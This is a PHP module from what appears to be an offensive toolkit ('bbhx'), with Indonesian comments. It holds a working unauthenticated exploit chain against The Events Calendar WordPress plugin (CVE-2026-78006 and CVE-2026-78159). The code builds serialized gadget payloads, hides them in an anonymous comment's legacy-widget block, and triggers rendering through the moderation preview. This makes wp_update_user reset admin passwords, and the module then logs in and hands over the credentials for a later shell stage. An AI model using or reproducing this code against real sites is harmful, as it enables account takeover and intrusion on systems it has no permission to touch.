<?php
/**
 * bbhx — mod-tec
 * Modul unauth: The Events Calendar (CVE-2026-78006 object injection + CVE-2026-78159 callable).
 *
 * Alur (semua tanpa login):
 *   1. Cari halaman event (post tribe_events single, V2 template) yang punya form komentar.
 *   2. POST komentar anonymous yg isinya block `wp:legacy-widget` (idBase tribe-widget-events-list)
 *      + instance widget = base64(serialize(payload)).
 *   3. WP balikin redirect ke moderation-preview URL (?unapproved=N&moderation-hash=..) -> komentar
 *      pending kita ke-render tanpa approve. Template V2 TEC nge-`do_blocks()` atas HTML komentar,
 *      filter `enable_rendering_widget_copied()` nge-forge `wp_hash` integrity -> core legacy-widget
 *      mau unserialize instance kita.
 *   4. Dua rantai eksekusi (dua-duanya nyampe ke wp_update_user = reset password admin):
 *      A) gadget object injection: `Lazy_Post_Collection::__unserialize()` -> `custom_unserialize()`
 *         -> `array_map($callback, $ids)`; callback = wp_update_user, ids = [['ID'=>1,'user_pass'=><pass>]].
 *         (CVE-2026-78006; gadget callback bebas cuma jalan <= 6.17.3, 6.17.3.1+ dibatasi get_post dkk.)
 *      B) plain-array "classes" map: `Element_Classes::parse_array()` manggil value yang is_callable()
 *         -> wp_update_user(['ID'=>true,'user_pass'=>true]) = password admin jadi "1".
 *         (CVE-2026-78159; <= 6.17.3, 6.17.3.1+ cuma Closure yang dipanggil.)
 *   5. Verifikasi: login pakai password yang udah di-reset. Kalau OK -> $creds buat tahap login+shell.
 *
 * Butuh: plugin the-events-calendar aktif <= 6.17.3, komentar aktif di post tribe_events + option
 * "Show comments on event pages" (showComments), dan theme classic (V2 template) — block theme yang
 * ngambil alih template biasanya gak ngeloop do_blocks() atas komentar.
 */

/** FQCN gadget TEC (Lazy_Post_Collection) — properti 'callback' + 'ids' dibaca __unserialize(). */
function tec_gadget_class() {
    return 'Tribe\\Events\\Collections\\Lazy_Post_Collection';
}

/**
 * Build serialized widget instance (buat di-base64 ke block attrs instance.encoded).
 *
 * $kind 'object'   => a:2:{i:0;<gadget>i:1;X}  — ekor invalid biar is_safe_widget_instance() balikin
 *                    false (guard lolos), tapi magic method __unserialize() tetep kepanggit saat
 *                    core unserialize beneran. $args: callback (string), ids (array).
 * $kind 'callable' => a:1:{s:7:"classes";<map>} — plain array, lolos guard jujur. $args: classes (array).
 */
function tec_widget_instance($kind, array $args) {
    if ($kind === 'object') {
        $cls   = tec_gadget_class();
        $props = 's:8:"callback";' . serialize((string) ($args['callback'] ?? ''))
               . 's:3:"ids";' . serialize($args['ids'] ?? []);
        $gadget = 'O:' . strlen($cls) . ':"' . $cls . '":2:{' . $props . '}';
        return 'a:2:{i:0;' . $gadget . 'i:1;X}';
    }
    return 'a:1:{s:7:"classes";' . serialize($args['classes'] ?? []) . '}';
}

/** Markup komentar: block wp:legacy-widget self-closing + teks random (hindari duplicate comment). */
function tec_comment_body($encoded, $token = '') {
    return '<!-- wp:legacy-widget {"idBase":"tribe-widget-events-list","instance":{"encoded":"'
        . $encoded . '","hash":"0"}} /-->' . "\n" . 'bbhx-' . $token;
}

/**
 * Cari halaman event (tribe_events single, V2 template) yang form komentarnya kebuka.
 * Kandidat: REST /wp/v2/tribe_events + bbhx_page_urls (home, sitemap, link internal).
 * Return ['url' => ..., 'postId' => ...] atau null.
 */
function tec_find_event(Http $h, $max = 25) {
    $cand = [];
    foreach (['/?rest_route=/wp/v2/tribe_events', '/wp-json/wp/v2/tribe_events'] as $ep) {
        $sep = has($ep, '?') ? '&' : '?';
        $r = $h->request($h->u($ep . $sep . 'per_page=10&_fields=id,link'));
        if ($r['code'] !== 200) continue;
        $j = json_decode($r['body'], true);
        if (is_array($j)) {
            foreach ($j as $p) if (!empty($p['link'])) $cand[] = $p['link'];
        }
        if ($cand) break;
    }
    foreach (bbhx_page_urls($h, $max) as $u) $cand[] = $u;
    $cand = array_values(array_unique(array_filter($cand)));

    foreach (array_slice($cand, 0, $max) as $u) {
        $r = bbhx_fetch_page($h, $u);
        if ($r['code'] !== 200) continue;
        $b = (string) $r['body'];
        if (!has($b, 'comment_post_ID')) continue;                       // gak ada form komentar
        if (!has($b, 'name="comment"') && !has($b, 'id="comment"')) continue;
        $isEvent = has($b, 'tribe-events-single-event-description')
            || has($b, 'single-tribe_events')
            || has($b, 'tribe-events-pg-template');
        if (!$isEvent) continue;                                          // bukan single event V2 TEC
        if (!preg_match('/name=["\']comment_post_ID["\'][^>]*value=["\'](\d+)["\']/i', $b, $m)
            && !preg_match('/value=["\'](\d+)["\'][^>]*name=["\']comment_post_ID["\']/i', $b, $m)) continue;
        return ['url' => $u, 'postId' => $m[1]];
    }
    return null;
}

/** POST komentar ke wp-comments-post.php; FOLLOWLOCATION on -> url/body = halaman preview komentar. */
function tec_post_comment(Http $h, array $ev, $commentBody) {
    $host = parse_url($h->base, PHP_URL_HOST) ?: 'example.com';
    $host = preg_replace('/[^A-Za-z0-9.-]/', '', $host);
    return $h->request($h->u('/wp-comments-post.php'), http_build_query([
        'author'          => 'bbhx',
        'email'           => 'bbhx@' . $host,
        'url'             => '',
        'comment'         => $commentBody,
        'comment_post_ID' => $ev['postId'],
        'comment_parent'  => '0',
        'submit'          => 'Post Comment',
    ]));
}

/** Render preview komentar + tribe_paged=99 (biarin query widget kosong -> messages.php ke-load utk rantai B). */
function tec_render_preview(Http $h, $previewUrl) {
    if (!$previewUrl) return null;
    // buang fragment (#comment-N) dulu — kalau enggak, "&tribe_paged=99" nyangkut di fragment & diabaikan WP
    $previewUrl = preg_replace('/#.*$/', '', (string) $previewUrl);
    $sep = has($previewUrl, '?') ? '&' : '?';
    return $h->request($previewUrl . $sep . 'tribe_paged=99');
}

/** Coba login pake kandidat user + password; return user yg berhasil atau null. */
function tec_try_login(Http $h, array $users, $pass) {
    foreach (array_unique(array_filter($users)) as $u) {
        if (wp_login($h, $u, $pass)) return $u;
    }
    return null;
}

/**
 * Modul unauth The Events Calendar <= 6.17.3 (CVE-2026-78006 + CVE-2026-78159).
 * Return true + isi $creds kalau admin ke-reset dan bisa di-login.
 *
 * @param array $userCandidates login user dari recon (buat dicoba di-login setelah password di-reset).
 */
function try_tec(Http $h, &$creds = null, $knownPatched = false, $version = null, array $userCandidates = []) {
    if ($knownPatched) {
        warn('the-events-calendar v' . $version . ' terdeteksi -> udah ditambal (butuh <= 6.17.3; '
            . '6.17.3.1+ callable/gadget dibatasi, 6.17.4.1+ guard-nya beneran bener)');
        return false;
    }
    $ev = tec_find_event($h);
    if (!$ev) {
        warn('the-events-calendar: halaman event + form komentar gak ketemu (butuh post tribe_events single '
            . 'yang komentarnya aktif & ke-render V2 template; theme classic)');
        return false;
    }
    dbg('tec: event=' . $ev['url'] . ' post=' . $ev['postId']);

    $pass = 'Bbhx!' . bin2hex(random_bytes(4)) . 'aA1';
    $cand = array_merge($userCandidates, ['admin']);
    $token = bin2hex(random_bytes(3));

    // --- Rantai A: object injection gadget -> array_map('wp_update_user', ids) = reset password admin (ID 1..3)
    info('tec: coba gadget object-injection (Lazy_Post_Collection -> wp_update_user)...');
    $ids = [];
    for ($i = 1; $i <= 3; $i++) $ids[] = ['ID' => $i, 'user_pass' => $pass];
    $instA = tec_widget_instance('object', ['callback' => 'wp_update_user', 'ids' => $ids]);
    $rA = tec_post_comment($h, $ev, tec_comment_body(base64_encode($instA), $token . 'a'));
    dbg('tec: rantai A POST code=' . $rA['code'] . ' url=' . ($rA['url'] ?? '?'));
    tec_render_preview($h, $rA['url'] ?? null);
    $who = tec_try_login($h, $cand, $pass);
    if ($who) {
        ok('tec: gadget wp_update_user jalan -> admin "' . $who . '" ke-reset, bisa di-login');
        $creds = ['user' => $who, 'pass' => $pass];
        return true;
    }

    // --- Rantai B: plain-array "classes" map -> callable wp_update_user = password admin jadi "1"
    info('tec: coba callable "classes" map (Element_Classes::parse_array -> wp_update_user)...');
    $instB = tec_widget_instance('callable', ['classes' => ['ID' => true, 'user_pass' => true, 'zz' => 'wp_update_user']]);
    $rB = tec_post_comment($h, $ev, tec_comment_body(base64_encode($instB), $token . 'b'));
    dbg('tec: rantai B POST code=' . $rB['code'] . ' url=' . ($rB['url'] ?? '?'));
    tec_render_preview($h, $rB['url'] ?? null);
    $who = tec_try_login($h, $cand, '1');
    if ($who) {
        ok('tec: callable wp_update_user jalan -> admin "' . $who . '" password-nya jadi "1", bisa di-login');
        $creds = ['user' => $who, 'pass' => '1'];
        return true;
    }

    warn('tec: admin gagal di-reset/di-login (komentar ke-render tapi wp_update_user gak ngefek? '
        . 'cek komentar active + V2 template + versi <= 6.17.3)');
    return false;
}
